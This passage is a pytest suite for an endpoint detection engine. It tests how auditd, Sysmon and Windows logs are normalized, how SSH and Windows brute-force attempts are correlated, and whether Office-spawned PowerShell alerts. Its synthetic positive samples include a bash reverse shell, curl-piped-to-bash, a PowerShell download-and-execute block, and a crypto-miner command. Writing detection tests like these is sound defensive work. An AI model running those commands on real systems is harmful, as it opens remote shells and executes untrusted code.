import pytest

from app.ingestion.normalization import normalize_event
from app.models.detection import Batch
from app.services.attack_taxonomy import classify_attack
from app.services import detection_engine


@pytest.fixture(autouse=True)
def clear_correlation_state(correlation_redis):
    detection_engine.correlation_engine.reset()
    yield
    detection_engine.correlation_engine.reset()


def _analyze(monkeypatch, record):
    saved = []
    monkeypatch.setattr(detection_engine, "save_alert", lambda *args: saved.append(args))
    monkeypatch.setattr(detection_engine, "is_alert_suppressed", lambda *args: False)
    monkeypatch.setattr(detection_engine, "match_event_indicators", lambda _event: [])
    monkeypatch.setattr(detection_engine.rule_repository, "get_states", lambda *_args: {})
    record.setdefault("synthetic", True)
    event = normalize_event(record)
    batch = Batch(agent_id="endpoint-01", hostname="workstation-01", events=[event])
    return detection_engine.analyze(batch, batch.events[0]), saved


def test_auditd_execve_process_fields_reach_linux_detection_rules(monkeypatch):
    record = {
        "source": "log",
        "platform": "linux",
        "channel": "linux-auditd",
        "timestamp": 1_800_000_000,
        "synthetic": True,
        "log": (
            'type=EXECVE msg=audit(1800000000.001:456): argc=3 '
            'a0="/usr/bin/masscan" a1="-p" a2="80"'
        ),
    }

    event = Batch(
        agent_id="endpoint-01",
        hostname="workstation-01",
        events=[normalize_event(record)],
    ).events[0]
    assert event.source == "process"
    assert event.channel == "linux-auditd"
    assert event.event_id == 456
    assert event.process_name == "/usr/bin/masscan"
    assert event.command_line == "/usr/bin/masscan -p 80"
    assert event.fields["Argv"] == ["/usr/bin/masscan", "-p", "80"]

    count, saved = _analyze(monkeypatch, record)

    assert count >= 1
    assert any(alert[3] == 6007 for alert in saved)


def test_office_parent_spawning_script_host_alerts_with_context(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 1,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "timestamp": 1_800_000_000,
            "Message": (
                "Process Create:\n"
                "ProcessGuid: {11111111-1111-1111-1111-111111111111}\n"
                "ProcessId: 4321\n"
                "Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\n"
                "CommandLine: powershell.exe -NoProfile -File C:\\Users\\demo\\report.ps1\n"
                "User: DEMO\\analyst\n"
                "ParentProcessGuid: {22222222-2222-2222-2222-222222222222}\n"
                "ParentProcessId: 1234\n"
                "ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\n"
                "ParentCommandLine: WINWORD.EXE"
            ),
        },
    )

    assert count == 1
    assert saved[0][3:6] == (
        4101,
        6,
        "Office application launched a script-capable child",
    )
    assert "ParentImage=C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" in saved[0][7]
    assert "Image=C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" in saved[0][7]
    assert "CommandLine=powershell.exe -NoProfile -File C:\\Users\\demo\\report.ps1" in saved[0][7]
    assert "User=DEMO\\analyst" in saved[0][7]
    assert "ParentProcessId=1234" in saved[0][7]
    assert saved[0][9] is True


def test_office_download_task_sequence_emits_explainable_correlation(monkeypatch):
    office_count, office_alerts = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "ParentProcessName": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
                "SubjectUserName": "LAB\\analyst",
                "CommandLine": "powershell.exe -NoProfile -File C:\\Lab\\report.ps1",
            },
        },
    )
    download_count, download_alerts = _analyze(
        monkeypatch,
        {
            "EventID": 4104,
            "Channel": "Microsoft-Windows-PowerShell/Operational",
            "timestamp": 1_800_000_030,
            "EventData": {
                "ScriptBlockText": "$client.DownloadString($uri); Invoke-Expression $content",
            },
            "Message": "PowerShell script block",
        },
    )
    task_count, task_alerts = _analyze(
        monkeypatch,
        {
            "EventID": 4698,
            "Channel": "Security",
            "timestamp": 1_800_000_060,
            "EventData": {"TaskName": "\\Lab\\Updater"},
            "Message": "Scheduled task created",
        },
    )

    assert office_count == 1
    assert office_alerts[0][3] == 4101
    assert download_count == 1
    assert download_alerts[0][3] == 4102
    assert task_count == 2
    assert [alert[3] for alert in task_alerts] == [4305, 9201]
    assert "Stages=4101,4102,4305" in task_alerts[1][7]
    assert "MITRE=T1059.001,T1053.005" in task_alerts[1][7]
    assert task_alerts[1][9] is True


def test_encoded_powershell_sigma_rule_matches_normalized_process(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "source": "process",
            "source_type": "process",
            "platform": "windows",
            "channel": "Security",
            "event_id": 4688,
            "process_name": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "command_line": "powershell.exe -EncodedCommand VABFAFMAVA==",
            "user": "LAB\\test-user",
            "log": "Synthetic encoded PowerShell process creation",
        },
    )

    assert count == 1
    assert saved[0][3] == 4301


def test_allowlisted_match_does_not_block_next_eligible_rule(monkeypatch):
    saved = []
    normalized_event = normalize_event(
        {
            "source": "process",
            "source_type": "process",
            "event_id": 4688,
            "process_name": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "log": "Synthetic process creation",
            "synthetic": True,
        }
    )
    batch = Batch(
        agent_id="endpoint-01", hostname="workstation-01", events=[normalized_event]
    )
    event = batch.events[0]
    monkeypatch.setattr(
        detection_engine,
        "RULES",
        [
            {
                "id": 98001,
                "source": event.source,
                "level": 5,
                "desc": "Allowlisted match",
                "matcher": lambda _event: True,
            },
            {
                "id": 98002,
                "source": event.source,
                "level": 5,
                "desc": "Eligible match",
                "matcher": lambda _event: True,
            },
        ],
    )
    monkeypatch.setattr(
        detection_engine.rule_repository,
        "enabled_rule_ids",
        lambda: frozenset({98001, 98002}),
    )
    monkeypatch.setattr(
        detection_engine.rule_repository,
        "is_allowlisted",
        lambda rule_id, _event: rule_id == 98001,
    )
    monkeypatch.setattr(detection_engine, "is_alert_suppressed", lambda *_args: False)
    monkeypatch.setattr(
        detection_engine, "_emit_parent_rollups", lambda *_args, **_kwargs: 0
    )
    monkeypatch.setattr(
        detection_engine, "_emit_correlation_signals", lambda *_args, **_kwargs: 0
    )

    fired = detection_engine._analyze_event(
        batch, event, alert_sink=lambda *args: saved.append(args)
    )

    assert fired == 1
    assert [alert[3] for alert in saved] == [98002]


@pytest.mark.parametrize(
    ("channel", "event_id", "image_field", "command_line"),
    [
        ("Security", 4688, "NewProcessName", "nmap.exe -sV 192.0.2.10"),
        (
            "Microsoft-Windows-Sysmon/Operational",
            1,
            "Image",
            "nmap.exe -sn 192.0.2.10",
        ),
    ],
)
def test_nmap_process_creation_matches_all_scan_flags_and_sources(
    monkeypatch, channel, event_id, image_field, command_line
):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": event_id,
            "Channel": channel,
            "timestamp": 1_800_000_000,
            "EventData": {
                image_field: r"C:\Program Files (x86)\Nmap\nmap.exe",
                "CommandLine": command_line,
                "SubjectUserName": "LAB\\analyst",
            },
            "Message": "Synthetic Nmap process creation",
        },
    )

    assert count == 1
    assert saved[0][3:6] == (5141, 3, "Nmap network scanner execution")
    assert "MITRE=T1046" in saved[0][7]


def test_web_scanner_alert_evidence_identifies_tool_from_structured_user_agent(
    monkeypatch,
):
    count, saved = _analyze(
        monkeypatch,
        {
            "source_type": "web_server",
            "source_ip": "198.51.100.24",
            "url": "/.git/config",
            "user_agent": "Mozilla/5.0 (compatible; SpiderFoot/4.0)",
            "status_code": 404,
            "Message": "GET /.git/config",
        },
    )

    assert count >= 1
    scanner_alert = next(alert for alert in saved if alert[3] == 5201)
    assert "UserAgent=Mozilla/5.0 (compatible; SpiderFoot/4.0)" in scanner_alert[7]
    classification = classify_attack(
        description=scanner_alert[5],
        evidence=scanner_alert[7],
    )
    assert classification["attack_type"] == "Vulnerability scanning"
    assert classification["attack_tool"] == "SpiderFoot"


@pytest.mark.parametrize(
    "source_ip_field",
    [
        "SourceNetworkAddress",
        "SourceIp",
        "SourceAddress",
        "ClientIP",
        "RemoteIP",
        "source-ip",
        "src-ip",
        "client_addr",
        "RemoteAddress",
    ],
)
def test_alert_captures_source_ip_aliases_without_using_destination(
    monkeypatch, source_ip_field
):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Program Files (x86)\Nmap\nmap.exe",
                "CommandLine": "nmap.exe -sV 192.0.2.10",
                source_ip_field: "203.0.113.25",
                "DestinationIp": "192.0.2.10",
            },
            "Message": "Synthetic Nmap process creation",
        },
    )

    assert count == 1
    assert saved[0][6] == "203.0.113.25"
    assert "203.0.113.25" in saved[0][7]
    assert saved[0][13]["source_ip"] == "203.0.113.25"
    assert saved[0][13]["destination_ip"] == "192.0.2.10"
    assert saved[0][14][0]["source_ip"] == "203.0.113.25"
    assert saved[0][14][0]["target_ip"] == "192.0.2.10"


def test_destination_only_ip_is_not_stored_as_alert_source_ip(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": r"C:\Program Files (x86)\Nmap\nmap.exe",
                "CommandLine": "nmap.exe -sV 192.0.2.10",
                "DestinationIp": "192.0.2.10",
            },
            "Message": "Synthetic Nmap process creation",
        },
    )

    assert count == 1
    assert saved[0][6] is None
    assert saved[0][13]["destination_ip"] == "192.0.2.10"
    assert saved[0][14][0]["source_ip"] is None
    assert saved[0][14][0]["target_ip"] == "192.0.2.10"


def test_alert_preserves_source_and_target_ip_in_event_context(monkeypatch):
    monkeypatch.setattr(detection_engine, "is_alert_suppressed", lambda *_args: False)
    monkeypatch.setattr(detection_engine, "match_event_indicators", lambda _event: [])
    event = normalize_event(
        {
            "source": "log",
            "source_type": "firewall",
            "event_id": 42,
            "timestamp": 1_800_000_000,
            "src_ip": "203.0.113.25",
            "dst_ip": "192.0.2.10",
            "log": "Synthetic firewall connection",
            "synthetic": True,
        }
    )
    batch = Batch(agent_id="endpoint-01", hostname="workstation-01", events=[event])
    event = batch.events[0]
    saved = []

    count = detection_engine._emit_alert(
        batch,
        event,
        4999,
        7,
        "Synthetic network detection",
        None,
        "Synthetic network event",
        alert_sink=lambda *args: saved.append(args),
    )

    assert count == 1
    assert saved[0][6] == "203.0.113.25"
    assert saved[0][13]["source_ip"] == "203.0.113.25"
    assert saved[0][13]["destination_ip"] == "192.0.2.10"
    assert saved[0][14][0] == {
        "event_id": "42",
        "event_time": "2027-01-15T08:00:00.000000Z",
        "hostname": "workstation-01",
        "source": "log",
        "source_type": "firewall",
        "source_ip": "203.0.113.25",
        "target_ip": "192.0.2.10",
    }


def test_benign_process_lookalikes_do_not_alert(monkeypatch):
    benign_records = [
        {
            "EventID": 1,
            "Message": (
                "Process Create:\n"
                "Image: C:\\Windows\\System32\\notepad.exe\n"
                "ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
            ),
        },
        {
            "EventID": 1,
            "Message": (
                "Process Create:\n"
                "Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\n"
                "ParentImage: C:\\Windows\\explorer.exe"
            ),
        },
        {
            "EventID": 1,
            "Message": (
                "Process Create:\n"
                "Image: C:\\Program Files\\Microsoft Office\\root\\Office16\\OfficeClickToRun.exe\n"
                "CommandLine: OfficeClickToRun.exe /update\n"
                "ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
            ),
        },
        {
            "EventID": 1,
            "Message": (
                "Process Create:\n"
                "Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\n"
                "CommandLine: powershell.exe -NoProfile -File C:\\Admin\\maintenance.ps1\n"
                "ParentImage: C:\\Windows\\explorer.exe"
            ),
        },
        {
            "EventID": 1,
            "Message": (
                "Process Create:\n"
                "Image: C:\\Windows\\System32\\wscript.exe\n"
                "ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE"
            ),
        },
        {
            "EventID": 5,
            "Message": (
                "Process Terminated:\n"
                "Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\n"
                "ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
            ),
        },
    ]

    for record in benign_records:
        count, saved = _analyze(monkeypatch, record)
        assert count == 0
        assert saved == []


def test_linux_ssh_rule_requires_explicit_linux_platform(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {"message": "Failed password for admin from 192.0.2.10"},
    )
    assert count == 0
    assert saved == []

    count, saved = _analyze(
        monkeypatch,
        {
            "platform": "windows",
            "message": "Failed password for admin from 192.0.2.10",
        },
    )
    assert count == 0
    assert saved == []

    count, saved = _analyze(
        monkeypatch,
        {
            "platform": "linux",
            "message": "Failed password for admin from 192.0.2.10",
        },
    )
    assert count == 1
    assert saved[0][3] == 1001


@pytest.mark.parametrize(
    ("rule_id", "positive", "negative"),
    [
        (
            1001,
            {"source": "log", "platform": "linux",
             "log": "Failed password for demo from 192.0.2.10"},
            {"source": "log", "platform": "linux",
             "log": "Accepted publickey for demo from 192.0.2.10"},
        ),
        (
            1002,
            {"source": "log", "platform": "linux",
             "log": "Invalid user guest from 192.0.2.11"},
            {"source": "log", "platform": "linux",
             "log": "Accepted publickey for guest from 192.0.2.11"},
        ),
        (
            1003,
            {"source": "log", "platform": "linux",
             "log": "Accepted publickey for root from 192.0.2.12"},
            {"source": "log", "platform": "linux",
             "log": "Accepted publickey for demo from 192.0.2.12"},
        ),
        (
            2001,
            {"source": "log", "platform": "linux",
             "log": "sudo: demo : TTY=pts/0 ; COMMAND=/usr/bin/id"},
            {"source": "log", "platform": "linux",
             "log": "sudo: demo : TTY=pts/0 ; PWD=/home/demo"},
        ),
        (
            2002,
            {"source": "log", "platform": "linux",
             "log": "sudo: 3 incorrect password attempts"},
            {"source": "log", "platform": "linux",
             "log": "sudo: demo : TTY=pts/0 ; PWD=/home/demo"},
        ),
        (
            3002,
            {"source": "fim", "platform": "linux",
             "log": "modified: /etc/shadow"},
            {"source": "fim", "platform": "linux",
             "log": "modified: /home/demo/notes.txt"},
        ),
        (
            4001,
            {"source": "process", "platform": "linux",
             "command_line": "bash -c 'bash -i >& /dev/tcp/192.0.2.13/4444 0>&1'"},
            {"source": "process", "platform": "linux",
             "command_line": "bash -c 'printf hello'"},
        ),
        (
            4002,
            {"source": "process", "platform": "linux",
             "command_line": "curl https://example.invalid/tool.sh | bash"},
            {"source": "process", "platform": "linux",
             "command_line": "curl https://example.invalid/tool.sh -o tool.sh"},
        ),
        (
            4003,
            {"source": "process", "platform": "linux",
             "command_line": "xmrig --donate-level 1"},
            {"source": "process", "platform": "linux",
             "command_line": "sha256sum installer.tar.gz"},
        ),
        (
            4004,
            {"source": "process", "platform": "linux",
             "command_line": "chmod 4755 /tmp/helper"},
            {"source": "process", "platform": "linux",
             "command_line": "chmod 0755 /tmp/helper"},
        ),
    ],
)
def test_builtin_linux_patterns_match_and_nonmatches(
    monkeypatch, rule_id, positive, negative
):
    count, saved = _analyze(monkeypatch, positive)
    assert count == 1
    assert saved[0][3] == rule_id

    count, saved = _analyze(monkeypatch, negative)
    assert count == 0
    assert saved == []


def test_ssh_bruteforce_requires_five_failures_within_sixty_seconds(monkeypatch):
    all_saved = []
    for index in range(4):
        _, saved = _analyze(
            monkeypatch,
            {
                "source": "log",
                "platform": "linux",
                "timestamp": 1_800_000_000 + index * 10,
                "log": "Failed password for demo from 192.0.2.20",
            },
        )
        all_saved.extend(saved)
    assert not any(alert[3] == 1100 for alert in all_saved)

    _, saved = _analyze(
        monkeypatch,
        {
            "source": "log",
            "platform": "linux",
            "timestamp": 1_800_000_040,
            "log": "Failed password for demo from 192.0.2.20",
        },
    )
    all_saved.extend(saved)
    assert sum(alert[3] == 1100 for alert in all_saved) == 1


def test_ssh_failures_outside_sixty_seconds_do_not_complete_correlation(monkeypatch):
    all_saved = []
    for index in range(4):
        _, saved = _analyze(
            monkeypatch,
            {
                "source": "log",
                "platform": "linux",
                "timestamp": 1_800_000_000 + index,
                "log": "Failed password for demo from 192.0.2.21",
            },
        )
        all_saved.extend(saved)
    _, saved = _analyze(
        monkeypatch,
        {
            "source": "log",
            "platform": "linux",
            "timestamp": 1_800_000_061,
            "log": "Failed password for demo from 192.0.2.21",
        },
    )
    all_saved.extend(saved)

    assert not any(alert[3] == 1100 for alert in all_saved)


def test_ssh_frequency_correlation_accepts_late_but_not_stale_events(monkeypatch):
    records = [
        (100, "Failed password for demo from 192.0.2.10"),
        (140, "Failed password for demo from 192.0.2.10"),
        (145, "Failed password for demo from 192.0.2.10"),
        (149, "Failed password for demo from 192.0.2.10"),
    ]
    for timestamp, message in records:
        _, saved = _analyze(
            monkeypatch,
            {"platform": "linux", "timestamp": timestamp, "log": message},
        )
        assert all(alert[3] != 1100 for alert in saved)

    _, stale = _analyze(
        monkeypatch,
        {
            "platform": "linux",
            "timestamp": 28,
            "log": "Failed password for demo from 192.0.2.10",
        },
    )
    assert all(alert[3] != 1100 for alert in stale)

    _, final = _analyze(
        monkeypatch,
        {
            "platform": "linux",
            "timestamp": 159,
            "log": "Failed password for demo from 192.0.2.10",
        },
    )
    assert [alert[3] for alert in final] == [1001, 1100]

    _, stale_after_trigger = _analyze(
        monkeypatch,
        {
            "platform": "linux",
            "timestamp": 28,
            "log": "Failed password for demo from 192.0.2.10",
        },
    )
    assert all(alert[3] != 1100 for alert in stale_after_trigger)


def test_repeated_windows_failures_outside_five_minutes_do_not_correlate(monkeypatch):
    for index in range(5):
        count, saved = _analyze(
            monkeypatch,
            _windows_logon(
                4625,
                1_800_000_000 + index,
                LogonType="3",
                IpAddress="192.0.2.81",
                TargetUserName="lab-user",
            ),
        )
        assert count == 0
        assert saved == []

    count, saved = _analyze(
        monkeypatch,
        _windows_logon(
            4624,
            1_800_000_301,
            LogonType="3",
            IpAddress="192.0.2.81",
            TargetUserName="lab-user",
        ),
    )
    assert count == 0
    assert saved == []


def test_ordinary_sysmon_file_creation_is_not_an_attack_alert(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 11,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "timestamp": 1_800_000_000,
            "Message": (
                "File created:\n"
                "TargetFilename: C:\\Users\\demo\\Documents\\notes.txt"
            ),
        },
    )

    assert count == 0
    assert saved == []


def _windows_logon(event_id, ts, synthetic=True, **event_data):
    return {
        "EventID": event_id,
        "Channel": "Security",
        "timestamp": ts,
        "synthetic": synthetic,
        "EventData": event_data,
        "Message": f"Windows Security event {event_id}",
    }


def test_repeated_windows_failures_followed_by_same_user_success_alerts(monkeypatch):
    total = 0
    for index in range(5):
        count, _ = _analyze(
            monkeypatch,
            _windows_logon(
                4625,
                1_800_000_000 + index * 10,
                LogonType="3",
                IpAddress="192.0.2.55",
                TargetUserName="lab-user",
            ),
        )
        total += count
    assert total == 0

    count, saved = _analyze(
        monkeypatch,
        _windows_logon(
            4624,
            1_800_000_060,
            LogonType="3",
            IpAddress="192.0.2.55",
            TargetUserName="LAB-USER",
        ),
    )

    assert count == 1
    assert saved[0][3:6] == (
        1201,
        10,
        "Repeated Windows logon failures followed by success",
    )
    assert saved[0][6] == "192.0.2.55"
    assert saved[0][8] == "4624"
    assert saved[0][9] is True
    assert "FailureCount=5" in saved[0][7]
    assert "LogonType=3" in saved[0][7]
    assert "TargetUserName=LAB-USER" in saved[0][7]
    assert "MITRE=T1110.001" in saved[0][7]
    assert "EventTimeUTC=2027-01-15T08:01:00.000000Z" in saved[0][7]
    assert "4625 failure 1 at 2027-01-15T08:00:00.000000Z" in saved[0][7]


def test_windows_logon_correlation_does_not_skip_ordinary_rule_matches(monkeypatch):
    for index in range(5):
        count, saved = _analyze(
            monkeypatch,
            _windows_logon(
                4625,
                1_800_000_000 + index * 10,
                LogonType="10",
                IpAddress="198.51.100.55",
                TargetUserName="Administrator",
            ),
        )
        assert count == 0
        assert saved == []

    count, saved = _analyze(
        monkeypatch,
        _windows_logon(
            4624,
            1_800_000_060,
            LogonType="10",
            IpAddress="198.51.100.55",
            TargetUserName="Administrator",
        ),
    )

    assert count == 2
    # Rule 5899 remains the first ordinary match even though 5101 also matches.
    assert [alert[3] for alert in saved] == [1201, 5899]


def test_few_mistyped_passwords_and_admin_logon_are_benign(monkeypatch):
    for index in range(3):
        count, saved = _analyze(
            monkeypatch,
            _windows_logon(
                4625,
                1_800_000_000 + index * 10,
                LogonType="10",
                IpAddress="192.0.2.70",
                TargetUserName="admin-user",
            ),
        )
        assert count == 0
        assert saved == []

    count, saved = _analyze(
        monkeypatch,
        _windows_logon(
            4624,
            1_800_000_040,
            LogonType="10",
            IpAddress="192.0.2.70",
            TargetUserName="admin-user",
        ),
    )
    assert count == 0
    assert saved == []


def test_synthetic_and_operational_logon_events_never_correlate(monkeypatch):
    for index in range(5):
        _analyze(
            monkeypatch,
            _windows_logon(
                4625,
                1_800_000_000 + index,
                synthetic=True,
                LogonType="3",
                IpAddress="192.0.2.80",
                TargetUserName="lab-user",
            ),
        )

    count, saved = _analyze(
        monkeypatch,
        _windows_logon(
            4624,
            1_800_000_010,
            synthetic=False,
            LogonType="3",
            IpAddress="192.0.2.80",
            TargetUserName="lab-user",
        ),
    )
    assert count == 0
    assert saved == []

    count, saved = _analyze(
        monkeypatch,
        _windows_logon(
            4624,
            1_800_000_011,
            synthetic=True,
            LogonType="3",
            IpAddress="192.0.2.80",
            TargetUserName="lab-user",
        ),
    )
    assert count == 1
    assert saved[0][9] is True


def test_synthetic_ssh_failures_do_not_contribute_to_operational_correlation(monkeypatch):
    for index in range(4):
        _analyze(
            monkeypatch,
            {
                "source": "log",
                "platform": "linux",
                "synthetic": True,
                "timestamp": 1_800_000_000 + index,
                "log": "Failed password for demo from 192.0.2.100",
            },
        )

    count, saved = _analyze(
        monkeypatch,
        {
            "source": "log",
            "platform": "linux",
            "synthetic": False,
            "timestamp": 1_800_000_010,
            "log": "Failed password for demo from 192.0.2.100",
        },
    )

    assert count == 1
    assert saved[0][3] == 1001


def test_ocsf_authentication_fields_and_naive_time_are_normalized_as_utc():
    event = normalize_event(
        {
            "class_uid": 3002,
            "event_id": "4625",
            "time": "2027-01-15T12:00:00",
            "user": {"name": "lab-user"},
            "src_endpoint": {"ip": "192.0.2.90"},
            "logon_type": 10,
            "synthetic": True,
            "message": "Authentication failure",
        }
    )

    assert event["event_id"] == "4625"
    assert event["logon_type"] == "10"
    assert event["ip_address"] == "192.0.2.90"
    assert event["target_user_name"] == "lab-user"
    assert event["synthetic"] is True
    assert event["ts"] == 1_800_014_400


def test_security_message_labels_are_mapped_to_structured_logon_fields():
    event = normalize_event(
        {
            "EventID": 4625,
            "Channel": "Security",
            "timestamp": "2027-01-15T12:00:00Z",
            "Message": (
                "Logon Type: 10\n"
                "Source Network Address: 192.0.2.91\n"
                "TargetUserName: lab-user"
            ),
        }
    )

    assert event["platform"] == "windows"
    assert event["event_id"] == "4625"
    assert event["logon_type"] == "10"
    assert event["ip_address"] == "192.0.2.91"
    assert event["target_user_name"] == "lab-user"
    assert event["ts"] == 1_800_014_400
    assert event["fields"]["LogonType"] == "10"
    assert event["fields"]["IpAddress"] == "192.0.2.91"
    assert event["fields"]["TargetUserName"] == "lab-user"
    assert event["fields"]["EventID"] == "4625"
    assert event["fields"]["Channel"] == "Security"
    assert event["event_time"] == "2027-01-15T12:00:00.000000Z"
    assert event["ingest_time"].endswith("Z")


def test_sysmon_event_preserves_all_detection_and_hash_fields():
    event = normalize_event(
        {
            "EventID": 1,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "timestamp": "2027-01-15T04:00:00-08:00",
            "EventData": {
                "ProcessGuid": "{11111111-1111-1111-1111-111111111111}",
                "ProcessId": "1234",
                "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "CommandLine": "powershell.exe -NoProfile",
                "User": "LAB\\analyst",
                "ParentProcessGuid": "{22222222-2222-2222-2222-222222222222}",
                "ParentProcessId": "5678",
                "ParentImage": r"C:\Windows\explorer.exe",
                "ParentCommandLine": "explorer.exe",
                "Hashes": "SHA256=0123456789ABCDEF",
            },
            "Message": "Process Create",
        }
    )

    assert event["process_name"].endswith("powershell.exe")
    assert event["parent_process_name"] == r"C:\Windows\explorer.exe"
    assert event["command_line"] == "powershell.exe -NoProfile"
    assert event["user"] == "LAB\\analyst"
    assert event["event_id"] == "1"
    assert event["channel"] == "Microsoft-Windows-Sysmon/Operational"
    assert event["fields"]["Image"] == event["process_name"]
    assert event["fields"]["ParentImage"] == event["parent_process_name"]
    assert event["fields"]["CommandLine"] == event["command_line"]
    assert event["fields"]["User"] == event["user"]
    assert event["fields"]["Hashes"] == "SHA256=0123456789ABCDEF"
    assert event["fields"]["ProcessGuid"] == (
        "{11111111-1111-1111-1111-111111111111}"
    )
    assert event["fields"]["ParentProcessGuid"] == (
        "{22222222-2222-2222-2222-222222222222}"
    )
    assert event["fields"]["EventID"] == "1"
    assert event["fields"]["Channel"] == "Microsoft-Windows-Sysmon/Operational"
    assert event["event_time"] == "2027-01-15T12:00:00.000000Z"
    assert event["ts"] == 1_800_014_400
    assert event["ingest_time"].endswith("Z")


@pytest.mark.parametrize(
    ("event_id", "channel"),
    [
        ("3", "Microsoft-Windows-Sysmon/Operational"),
        ("7", "Microsoft-Windows-Sysmon/Operational"),
        ("8", "Microsoft-Windows-Sysmon/Operational"),
        ("10", "Microsoft-Windows-Sysmon/Operational"),
        ("11", "Microsoft-Windows-Sysmon/Operational"),
        ("12", "Microsoft-Windows-Sysmon/Operational"),
        ("13", "Microsoft-Windows-Sysmon/Operational"),
        ("14", "Microsoft-Windows-Sysmon/Operational"),
        ("22", "Microsoft-Windows-Sysmon/Operational"),
        ("4648", "Security"),
        ("4672", "Security"),
        ("4698", "Security"),
        ("4722", "Security"),
        ("4768", "Security"),
        ("4769", "Security"),
        ("1102", "Security"),
        ("7045", "System"),
    ],
)
def test_unruled_windows_events_retain_structured_source_fields(event_id, channel):
    source_fields = {
        "Image": r"C:\Windows\System32\example.exe",
        "ParentImage": r"C:\Windows\explorer.exe",
        "CommandLine": "example.exe --test",
        "User": "LAB\\analyst",
        "Hashes": "SHA256=0123456789ABCDEF",
        "RemoteIp": "192.0.2.101",
    }
    event = normalize_event(
        {
            "EventID": event_id,
            "Channel": channel,
            "EventData": source_fields,
            "timestamp": 1_800_000_000,
            "Message": "Sanitized Windows event",
        }
    )

    assert event["event_id"] == event_id
    assert event["channel"] == channel
    assert event["fields"]["EventID"] == event_id
    assert event["fields"]["Channel"] == channel
    assert event["fields"]["Image"] == source_fields["Image"]
    assert event["fields"]["ParentImage"] == source_fields["ParentImage"]
    assert event["fields"]["CommandLine"] == source_fields["CommandLine"]
    assert event["fields"]["User"] == source_fields["User"]
    assert event["fields"]["Hashes"] == source_fields["Hashes"]
    assert event["fields"]["RemoteIp"] == source_fields["RemoteIp"]
    assert event["fields"]["EventData"] == source_fields


def test_windows_system_timecreated_is_normalized_to_utc():
    event = normalize_event(
        {
            "EventID": 7045,
            "Channel": "System",
            "System": {
                "TimeCreated": {"SystemTime": "2027-01-15T20:00:00+08:00"}
            },
            "EventData": {"ServiceName": "LabService"},
            "Message": "A service was installed.",
        }
    )

    assert event["ts"] == 1_800_014_400
    assert event["event_time"] == "2027-01-15T12:00:00.000000Z"
    assert event["fields"]["ServiceName"] == "LabService"


def test_xml_named_eventdata_fields_remain_queryable():
    event_data = [
        {"Name": "Image", "Value": r"C:\Windows\System32\example.exe"},
        {"Name": "User", "Value": "LAB\\analyst"},
        {"Name": "DestinationIp", "Value": "192.0.2.111"},
        {"Name": "Hashes", "Value": "SHA256=0123456789ABCDEF"},
    ]
    event = normalize_event(
        {
            "EventID": 3,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "EventData": event_data,
            "Message": "Network connection detected.",
            "timestamp": "2027-01-15T12:00:00Z",
        }
    )

    assert event["fields"]["Image"] == r"C:\Windows\System32\example.exe"
    assert event["fields"]["User"] == "LAB\\analyst"
    assert event["fields"]["DestinationIp"] == "192.0.2.111"
    assert event["fields"]["Hashes"] == "SHA256=0123456789ABCDEF"
    assert event["fields"]["EventData"] == event_data


def test_security_4688_office_child_is_normalized_and_detected(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "NewProcessName": (
                    r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
                ),
                "NewProcessId": "0x1234",
                "ParentProcessName": (
                    r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
                ),
                "ProcessId": "0x5678",
                "SubjectUserName": "LAB\\analyst",
                "CommandLine": (
                    r"powershell.exe -NoProfile -File C:\Lab\report.ps1"
                ),
            },
        },
    )

    assert count == 1
    assert saved[0][3] == 4101
    assert "Event ID 4688" in saved[0][7]
    assert "User=LAB\\analyst" in saved[0][7]


def test_security_4688_benign_child_process_does_not_alert(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4688,
            "Channel": "Security",
            "EventData": {
                "NewProcessName": r"C:\Program Files\Microsoft Office\Updater.exe",
                "ParentProcessName": (
                    r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
                ),
                "CommandLine": "Updater.exe --check",
            },
        },
    )

    assert count == 0
    assert saved == []


def test_powershell_remote_download_and_dynamic_execution_alerts(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 4104,
            "Channel": "Microsoft-Windows-PowerShell/Operational",
            "timestamp": 1_800_000_000,
            "EventData": {
                "ScriptBlockId": "abc-123",
